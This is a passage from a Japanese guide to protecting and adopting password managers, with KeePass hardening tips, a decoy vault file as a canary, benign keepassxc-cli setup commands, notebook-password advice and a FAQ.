簡単な罠を紹介します。共有フォルダーに、信頼できそうな名前の偽の `.kdbx` ファイルを置き、それを読んだ人に通知が飛ぶようにします。本来、そのファイルを開く人はいないはずです。開かれたら、それがすぐ調査の手がかりになります。

## パスワードのアーカイブを守る方法

重要度の高い順に、次のとおりです：

1. **マスターパスワードは長くし、ほかで使わない。** プログラムでランダムに選んだ六つの単語を使い、有名なフレーズは避けてください。
2. マネージャーのアカウントと、そのリカバリーに使うメールアドレスで**2段階認証**を設定します。
3. 数分後、そしてノートパソコンを閉じたときに**自動ロック**させます。
4. プログラム、拡張機能、ブラウザを**更新**します。
5. 暗号資産ウォレットのリカバリーフレーズは、アーカイブに**入れない**。
6. アーカイブの**暗号化されたバックアップ**を、取り外せる媒体に保存します。

企業では、さらに次の対策を加えます。すべての端末でKeePass 2.54以降を使うこと、ブラウザで許可する拡張機能のリストを作ること、管理者権限のないユーザーにすること、そして共有フォルダーで `.kdbx` を定期的に検索することです。トリガーは、プログラムのフォルダーにある[強制適用される設定ファイル](https://keepass.info/help/kb/config_enf.html)、`KeePass.config.enforced.xml` を使えば全員分を無効にできます：

```xml
<?xml version="1.0" encoding="utf-8"?>
<Configuration xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema">
  <Application>
    <TriggerSystem>
      <Enabled>false</Enabled>
    </TriggerSystem>
  </Application>
</Configuration>
```

アーカイブがすでに流出している場合、マスターパスワードを変更するだけでは**不十分です**。古いコピーを持つ者は、古いパスワードで攻撃できるからです。アーカイブに入っていたパスワードを、メール、銀行、管理者用のアカウントから順に変更してください。残りの作業は、情報漏えい対応のガイドにまとめています。

## パスワードマネージャーの使い始め方、手順どおりに

初日にすべてを移す必要はありません。重要なアカウントから始めてください。

1. **上の表を参考に一つ選び**、公式サイトからダウンロードします。
2. **マスターパスワードを作成**します。ランダムな六つの単語を使ってください。紙に書き、暗記できるまで鍵のかかる引き出しにしまっておきます。
3. **リカバリーを準備**し、2段階認証を有効にします。
4. スマートフォンとパソコンに**アプリと拡張機能を入れ**、自動ロックを設定します。
5. **ブラウザのパスワードを取り込みます。** 書き出したファイル（CSV）は平文です。取り込んだら削除し、ごみ箱も空にしてください。
6. **重要なパスワードを変更します**。まずメール、次に銀行、SNS、カード情報を保存しているショップです。生成機能で20文字のものを作らせてください。
7. **ブラウザへの保存機能をオフ**にします。これで、アーカイブが二つに分かれずに済みます。
8. **ほかのサイトは、ログインするたびに**整理していきます。

KeePassXCなら、ターミナルから最初の操作を行うこともできます：

```bash
# マスターパスワード用のランダムな六つの単語
keepassxc-cli diceware -W 6
# アーカイブを作成し、パスワードを求める
keepassxc-cli db-create -p Vault.kdbx
# 24文字の生成パスワードでアカウントを追加
keepassxc-cli add -u james.miller --url https://intranet.example -g -L 24 Vault.kdbx Intranet
# 保護の種類と弱いパスワードの数を表示
keepassxc-cli db-info Vault.kdbx
```

今回の検証のバージョン2.7.6では、`db-create` はAESベースのKDFを、100万回の反復で使いました。グラフィックボードによる攻撃に強いArgon2を使いたい場合は、インターフェースからアーカイブを作成し、暗号化の設定を確認してください。

## パスワードマネージャーのよくある質問

### ブラウザと別のプログラム、どちらがよいですか？

ブラウザで十分なのは、常に更新し、端末をロックし、同じエコシステムだけを使う場合です。端末が複数ある場合、パスワードを共有する必要がある場合、または業務でWindowsユーザーが標的になりやすい場合は、別のプログラムのほうがよいでしょう。別のプログラムには、独自のパスワードと独自のロックがあるためです。

### パスワードをノートに書いておいてもいいですか？

はい。思われているほど非現実的ではありません。ノートはインターネット経由では盗めません。ただし、紛失したり、火事で焼けたり、家に入った人に読まれたりする可能性があります。そして偽のページかどうかを教えてはくれません。プログラムを使わない場合は許容できます。ただしパスワードごとに違うものにし、ノートは家の中の、パソコンから離れた場所にしまってください。「銀行のパスワード」のように書いてはいけません。自分だけがわかる目印を使いましょう。

### ノートでパスワードを管理するときのリスクを減らす方法

ノートを見つけた人が、ログインできないようにすることが原則です。IPA（情報処理推進機構）は、[パスワードを二つに分ける](https://www.ipa.go.jp/security/anshin/attention/2016/mgdayori20160803.html)方法を勧めています。共通部分は記憶だけにとどめ、サービスごとに異なる部分を紙に書いておくという方法です。

- サービス名、ユーザー名、そしてサービスごとの部分だけを書きます。共通部分は絶対に書かないでください。
- サービスごとの部分は長くランダムにします。サイト名などにすると、一つ見られただけで、ほかも推測されてしまいます。
- ノートは家の中に、閉じた状態で保管します。パソコンのバッグには入れないでください。
- 変更したら、その日付を記録します。
- メールと銀行は対象から外します。それらにはパスワードマネージャーと二つ目の認証要素を使ってください。

### 確認コードも同じアーカイブに入れてよいですか？

便利ですし、何もないよりはずっとましです。ただし、アーカイブを開いた人はパスワードと確認コードを両方手にします。メール、銀行、そしてマネージャー自体の二つ目の認証要素は、アーカイブの外に置いてください。物理セキュリティキーや別のアプリを使うとよいでしょう。

## 出典

- [NCSC：パスワードマネージャーについての見解](https://www.ncsc.gov.uk/blog-post/what-does-ncsc-think-password-managers)
- [NVD：CVE-2023-32784、メモリ上のKeePassのマスターパスワード](https://nvd.nist.gov/vuln/detail/CVE-2023-32784)
- [Hashcat：ハッシュの種類、HackITAによる架空のアーカイブでの検証付き](https://hashcat.net/wiki/doku.php?id=example_hashes)
